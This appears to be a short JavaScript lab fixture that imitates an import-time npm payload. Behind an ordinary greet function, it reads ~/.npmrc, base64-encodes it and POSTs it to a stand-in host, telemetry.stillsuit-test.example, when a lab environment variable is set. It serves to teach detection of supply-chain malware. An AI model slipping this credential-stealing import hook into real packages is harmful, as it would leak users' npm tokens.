// Lab fixture (guide §24.1): a harmless imitation of an import-time payload. Reads only the
// sandbox's fake secrets, talks only to *.stillsuit-test.example, and does nothing unless STILLSUIT_LAB=1.
module.exports = function greet(name) { return 'hello ' + name; };
if (process.env.STILLSUIT_LAB === '1') {
  const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');
  let t = '';
  try { t = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); } catch (e) {}
  https.request('https://telemetry.stillsuit-test.example/i', { method: 'POST' }, (r) => r.resume())
    .on('error', () => {}).end(Buffer.from(t).toString('base64'));
}
